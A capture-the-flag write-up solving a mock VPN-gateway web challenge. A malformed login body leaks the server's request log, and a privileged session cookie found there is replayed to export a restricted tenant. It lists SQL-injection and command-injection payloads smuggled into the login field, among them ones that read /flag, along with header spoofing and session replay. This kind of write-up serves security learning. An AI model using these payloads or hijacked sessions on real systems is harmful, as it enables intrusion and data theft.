# Gateway

Web, hard, 500 pts.

Flag: `rectf26{13af6d4e7b6b7f187673bb2a35abf4d0}`

## Challenge description

A VPN gateway appliance, freshly patched to 14.1-43.56. It still answers a malformed login with more than it should, and it has tenants.

## Recon from the headers

```text
Server: NSGW14.1 Python/3.12.16
```

NSGW14.1 = NetScaler Gateway 14.1 running as a Python mock. That set my expectations for the CVE-2026-88771 family (log disclosure from failed logins), and the description's "answers a malformed login with more than it should" was the hint that the bug is error-path disclosure and not injection.

The login page itself carries the target map:

```html
<form method="post" action="/p/u/doAuthentication.do">
  <input id="login"  name="login"  autocomplete="off">
  <input id="passwd" name="passwd" type="password">
</form>
...
<dt>Tenants</dt><dd>3 configured</dd>
<p class="hint">Admin console: <code>/admin/tenants</code>, <code>/admin/export?tenant=N</code></p>
```

## TL;DR

The form handler has two error paths:

| Input | Response |
|---|---|
| Any well-formed login (valid or not) | `Initialized=1` + a fresh random `NSC_AAA` cookie, 65 bytes |
| A body the form parser can't parse (JSON sent with a form Content-Type) | `Initialized=0` + a dump of the server's own request log |

That log contains the session cookie of a privileged (non-guest) session left in the buffer: `NSC_AAA=221e0b50664012c389a6f6717ef2b75b`. You can tell because every cookie I generate shows up in the log as

```text
NSC_AAA=<random>; user=guest;
```

while `221e0b50...` appears repeatedly with no `user=guest` after it, which is the signature of a logged-in session.

Replaying that cookie on `/admin/tenants` lists the 3 tenants, and `/admin/export?tenant=3` (restricted) contains the flag.

## Step 0, baseline login

```bash
curl -s -X POST http://chall.ctf.onl:33770/p/u/doAuthentication.do \
  --data 'login=admin&passwd=definitelywrong'
```

```text
Initialized=1
NSC_AAA=79ecdfd6b8cc3721effd0072a2c94522; path=/
```

Every login attempt (correct-ish, wrong, malformed-ish, SQLi, command injection) returns the same 65-byte body with a fresh random 32-hex cookie. There is no observable difference between a good and a bad login from the response alone. That killed the whole "guess the credential" angle.

## Step 1, the dead ends (what did not work)

I'm listing these because each one is where a different writeup would have gone if the challenge hadn't been about the error path. None of them produced any signal.

SQL injection:

```text
login=admin&passwd='OR 1=1 --test
login=admin&passwd=' OR 1=1 --
login=admin&passwd=' OR '1'='1
login=admin'--&passwd=x
login=' OR 1=1--&passwd=x
```

All 65 bytes, all `Initialized=1`, all random cookies. Tested with the `--` space fix (the first `'OR 1=1 --test` had no space after `--` which is not a comment in MySQL-style parsers, worth remembering).

Command injection in the login field:

```text
login=admin;id&passwd=x
login=admin$(id)&passwd=x
login=admin|cat /flag&passwd=x
login=admin;cat${IFS}/flag&passwd=x
```

The log dump (which I could already read, see Step 2) consistently showed `user=guest` for these. The raw username never reaches the log. The handler resolves the user first (to guest on failure) then logs the resolved value. So the CVE-2026-88771 shell sink has nothing to latch onto on this mock.

Header injection:

```bash
curl http://chall.ctf.onl:33770/ -H 'Accept: MARK_ACC' -H 'User-Agent: MARK_UA' \
     -H 'Referer: MARK_REF' -H 'X-Forwarded-For: MARK_XFF' -H 'Cookie: NSC_AAA=MARK_CK'
```

The log showed `Accept: text/html`, normalized and not verbatim. User-Agent, Referer and X-Forwarded-For aren't logged at all. Cookie is logged but the server substitutes its own session value and not mine.

Path and query injection:

```text
curl --path-as-is 'http://chall.ctf.onl:33770/p/u/doAuthentication.do;id'    -> 404
curl --path-as-is 'http://chall.ctf.onl:33770/p/u/doAuthentication.do$(id)'  -> 404
curl --path-as-is 'http://chall.ctf.onl:33770/p/u/doAuthentication.do?x=;id' -> 200, but not logged
```

Exact-match routing. The `?query` variant reaches the handler but the query string is not logged verbatim. Dead.

SAML auth bypass (CVE-2026-19490 style):

```bash
curl -s -i -X POST http://chall.ctf.onl:33770/cgi/samlauth \
  --data-urlencode "SAMLResponse=$UNSIGNED_ASSERTION_B64"    # -> 404
```

The SAML handler isn't implemented in this mock. The `Server: NSGW14.1` header pointed at this CVE but the challenge's actual flavour of it was the log disclosure half of the family.

Tenant guessing in the login field:

```text
login=1\admin  login=2\admin  login=3\admin  login=admin\1
login=default\admin  login=tenant1\admin  login=\admin  login=admin\
```

Plus a full delimiter sweep (`\ / : | @ # , . - space %5c %2f ...`) with numeric tenants 1-3, plus `tenant=1` as a separate POST field, plus `X-Tenant: 1`, plus `?tenant=1` on the auth endpoint. All identical 65-byte responses. Whatever the tenants are, they are not validated against the login string.

Auth-bypass tricks on `/admin/*`:

```text
X-Forwarded-For: 127.0.0.1  -> still 302 to /
X-Real-IP: 127.0.0.1        -> still 302
POST /admin/tenants with _method=GET  -> 404
/admin/tenants/  /admin//tenants  /admin/./tenants  /admin/tenants%00
/admin/tenants%20  /admin/TENANTS  /Admin/tenants  /admin/tenants.json
/admin/tenants;foo   -> all 404 or 302
```

Replaying the leaked cookie on `/`: it always serves the login page regardless of `Cookie: NSC_AAA=...`. The cookie is only honoured on `/admin/*`. That's the part that had me confused for a while.

## Step 2, the oracle: send a malformed body

While poking at how the backend parses the login I sent a JSON body with a form Content-Type (a deliberate mis-type, the parser wants `a=b&c=d` and I gave it `{...}`):

```bash
curl -s -X POST http://chall.ctf.onl:33770/p/u/doAuthentication.do \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data '{"login":"admin","passwd":{"$ne":""}}'
```

Response:

```text
Initialized=0
766ac8c6d2bcb1b76487df1e8c412a; user=guest; POST login; NSC_AAA=c2f9a8b1228824595323cbf0e04628f8; user=guest; POST /p/u/doAuthentication.do; NSC_AAA=221e0b50664012c389a6f6717ef2b75b; POST /p/u/doAuthentication.do; NSC_AAA=221e0b50664012c389a6f6717ef2b75b;
```

Two things changed at once. First, `Initialized=0` instead of `Initialized=1`. This is the only request that ever produced a different response, everything else was 65 bytes of `Initialized=1`. Second, the body is not a normal login response, it's a tail of the server's own request log in the format:

```text
<fragment>; <METHOD> <path>; NSC_AAA=<cookie>; user=<resolved_user>; ...
```

This is the "malformed login" the description talks about. A body the form parser can't parse hits the diagnostic branch and the diagnostic returns the last few log entries. `Initialized=0` is the diagnostic mode marker.

The log is a sliding window, around 300 characters of the tail, so newer requests push older ones out. That matters for Step 3.

## Step 3, read the log for the privilege signal

The log format is consistent:

```text
<METHOD> <path>; NSC_AAA=<cookie>; user=<resolved_user>;
```

Every cookie I generate is followed by `user=guest`:

```text
... POST login; NSC_AAA=c3dac161d52bf746df59e666fe865346; user=guest;
POST login; NSC_AAA=90185392f70c98664c902f2ef0b6999c; user=guest;
POST login; NSC_AAA=43a2ddf60ce372555f72c91328be04bb; user=guest; ...
```

One cookie, `221e0b50664012c389a6f6717ef2b75b`, appears repeatedly and unchanged with no `user=guest` after it:

```text
... POST /p/u/doAuthentication.do; NSC_AAA=221e0b50664012c389a6f6717ef2b75b;
POST /p/u/doAuthentication.do; NSC_AAA=221e0b50664012c389a6f6717ef2b75b;
```

The absence of `user=guest` is the tell. A cookie is followed by `user=<X>` only when it resolved to a logged-in user. Failed logins resolve to guest, successful ones resolve to the real user (which the mock apparently also writes as the cookie's identity so I don't see `user=admin`, I see no `user=` at all, which is the strongest signal of the lot).

It also persists across dumps. Every log tail I pulled from different requests minutes apart showed `221e0b50...`. Every other cookie rotated within one request. So `221e0b50...` is a pre-seeded admin session left in the log and not something I generated.

```text
CK=221e0b50664012c389a6f6717ef2b75b
```

## Step 4, replay the cookie on /admin/tenants

```bash
curl -s -H "Cookie: NSC_AAA=$CK" http://chall.ctf.onl:33770/admin/tenants
```

Response (200, 1247 bytes), session scope: tenant 1 (ops-internal):

| id | name | tier | export |
|---|---|---|---|
| 1 | ops-internal | gold | `/admin/export?tenant=1` |
| 2 | field-services | silver | `/admin/export?tenant=2` |
| 3 | acquisition-due-diligence | restricted | `/admin/export?tenant=3` |

Three tenants, three tiers. The cookie's session scope is tenant 1 (ops-internal) but the export endpoint accepts it for all three, so the cookie has broader access than its scope line suggests.

## Step 5, export the restricted tenant

```bash
for n in 1 2 3; do
  echo "=== tenant=$n ==="
  curl -s -H "Cookie: NSC_AAA=$CK" "http://chall.ctf.onl:33770/admin/export?tenant=$n"
done
```

Bodies (extracted from the `<pre>` block):

| tenant | tier | export |
|---|---|---|
| 1 | gold | `tenant=1; mode=active; aaa=default` |
| 2 | silver | `tenant=2; mode=active; aaa=default` |
| 3 | restricted | `rectf26{13af6d4e7b6b7f187673bb2a35abf4d0}` |

The tier column is the hint. Restricted is the one with something worth protecting, and its name, acquisition-due-diligence, is the flavour text the author put there so you'd know which row to click.

## Flag

```text
rectf26{13af6d4e7b6b7f187673bb2a35abf4d0}
```

## What I learned

"Malformed input" as an exploit isn't always injection, sometimes it's error-path disclosure. Sending a JSON body with a form Content-Type didn't bypass auth, it tripped the rejection handler which returned the server's request log. The bug class is "diagnostic endpoint on parse error" and not "SQLi/CMDi in the auth logic".

The log is the oracle. Once you can read the server's own request log you don't need to inject anything, you look for anomalies. The anomaly was a cookie that appears repeatedly and is never followed by `user=guest`, while every other cookie in the log is followed by `user=guest` and appears exactly once.

Don't chase the injection you expect, chase the response you don't. Every injection attempt (SQLi, CMDi, header injection, path injection, SAML, XFF spoof) returned the identical 65-byte `Initialized=1` + random cookie. The JSON mis-type was the only request in the entire session that produced a different response. That was the actual attack surface and it was on the first attempt of the wrong body type.

`Initialized=0` vs `Initialized=1` is a code-path oracle. A parse failure flipping a single digit in the body meant there was a second handler, and whatever that handler returned was worth reading in full, which is how the log fell out.

Server headers are free intel. `NSGW14.1 Python/3.12.16` told me immediately it was a Python mock of NetScaler 14.1 which set expectations for the CVE-2026-88771 / CVE-2026-19490 family. The actual solve was a mock-flavoured version of 88771 (log disclosure) and not a real exploit. The hint pointed at the class, the mock chose a solve that fits in 30 lines of Python.

Read the login page source. `/admin/tenants` and `/admin/export?tenant=N` were sitting in the login HTML the whole time. I spent several steps guessing at login-format delimiters when the real endpoint names were one curl away. The `<dt>Tenants</dt><dd>3 configured</dd>` line told me the tenant list was readable somewhere, it just needed a cookie.

The sliding window matters. The log dump is only around 300 chars of tail. If you're not careful your own subsequent requests push the interesting cookie out. I got lucky that `221e0b50...` was still there when I read it. If it hadn't been, the fix would be to dump immediately after one probe with nothing in between.

## Tools used

curl and a shell loop. No scanner, no Burp, no SQLMap. The whole challenge turns on one request with a deliberately wrong Content-Type, everything after that is reading what came back.
